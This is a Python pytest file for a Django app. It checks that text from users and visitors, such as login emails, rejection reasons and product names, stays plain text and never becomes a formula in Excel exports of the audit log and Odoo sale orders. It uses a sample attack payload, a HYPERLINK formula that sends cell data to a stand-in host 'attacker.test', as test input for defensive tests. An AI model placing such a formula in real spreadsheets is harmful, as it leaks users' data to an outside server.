"""Text written by anyone is never a formula in the Excel files, nor breaks them (phase 4b)."""

from datetime import UTC, date, datetime
from io import BytesIO
from uuid import uuid4

import pytest
from django.core.cache import cache
from openpyxl import load_workbook

from modules.accounting_export.infrastructure.files.odoo_sale_orders import (
    OdooSaleOrderXlsxFormatter,
)
from modules.accounting_export.ports.outbound.ports import QueuedLine, QueuedWorkOrder
from modules.shared_kernel.domain.security import RoleType

# What an attacker would try: a link that sends data of the sheet to another server.
FORMULA = '=HYPERLINK("http://attacker.test/?x="&A1,"Ver")'


def cells(content: bytes) -> list:
    sheet = load_workbook(BytesIO(content)).active
    return [cell for row in sheet.iter_rows() for cell in row if cell.value is not None]


@pytest.mark.django_db
def test_a_visitor_without_an_account_cannot_put_a_formula_in_the_activity_log(
    client, logged_in_client
):
    login = {"email": FORMULA, "password": "x"}
    response = client.post("/api/auth/login/", login, content_type="application/json")
    assert response.status_code == 401
    cache.clear()

    exported = logged_in_client(RoleType.ADMIN).get("/api/audit-log/export/")

    assert exported.status_code == 200
    found = cells(exported.content)
    assert any("attacker.test" in str(cell.value) for cell in found), "the attack is in the file"
    assert [cell.value for cell in found if cell.data_type == "f"] == []


@pytest.mark.django_db
def test_a_user_cannot_put_a_formula_in_the_activity_log(client, logged_in_client):
    admin = logged_in_client(RoleType.ADMIN)
    product = {"code": "XLS-1", "name": "Silla", "unit_of_measure": "Unidad"}
    product_id = admin.post("/api/products/", product, "json").json()["id"]
    request = {
        "full_name": "Solicitante",
        "email": "solicitante@example.com",
        "phone": "3000000000",
        "data_consent": True,
        "items": [{"product_id": product_id, "quantity": 1}],
    }
    quotation = admin.post("/api/chatbot/quotations/", request, "json").json()["id"]
    reason = {"reason": FORMULA}
    assert admin.post(f"/api/quotations/{quotation}/reject/", reason, "json").status_code == 200

    found = cells(admin.get("/api/audit-log/export/").content)

    assert FORMULA in [cell.value for cell in found], "the reason is kept as it was written"
    assert [cell.value for cell in found if cell.data_type == "f"] == []


@pytest.mark.django_db
@pytest.mark.parametrize("character", ["\x01", "\x0b", "\x1f"])
def test_invisible_characters_do_not_break_the_export(client, logged_in_client, character):
    login = {"email": f"a{character}b@example.com", "password": "x"}
    client.post("/api/auth/login/", login, content_type="application/json")
    cache.clear()

    exported = logged_in_client(RoleType.ADMIN).get("/api/audit-log/export/")

    assert exported.status_code == 200
    assert cells(exported.content)


def test_the_odoo_file_keeps_the_names_as_text_without_changing_them():
    item = QueuedLine(
        product_code="=1+1", description=FORMULA, unit_of_measure="Unidad", quantity=40
    )
    order = QueuedWorkOrder(
        id=uuid4(),
        number="OT-20261130-00001",
        quotation_number="COT-20261130-00001",
        created_at=datetime(2026, 11, 30, tzinfo=UTC),
        customer_tax_id="800197268-4",
        customer_name="=Colegio\x01",
        agreed_delivery_date=date(2026, 12, 18),
        items=(item,),
    )

    found = cells(OdooSaleOrderXlsxFormatter().format([order]))

    assert [cell.value for cell in found if cell.data_type == "f"] == []
    values = [cell.value for cell in found]
    # Odoo looks for the contact and the product by these exact texts.
    assert "=1+1" in values and FORMULA in values
    assert "=Colegio�" in values
    assert 40 in values  # numbers are still numbers
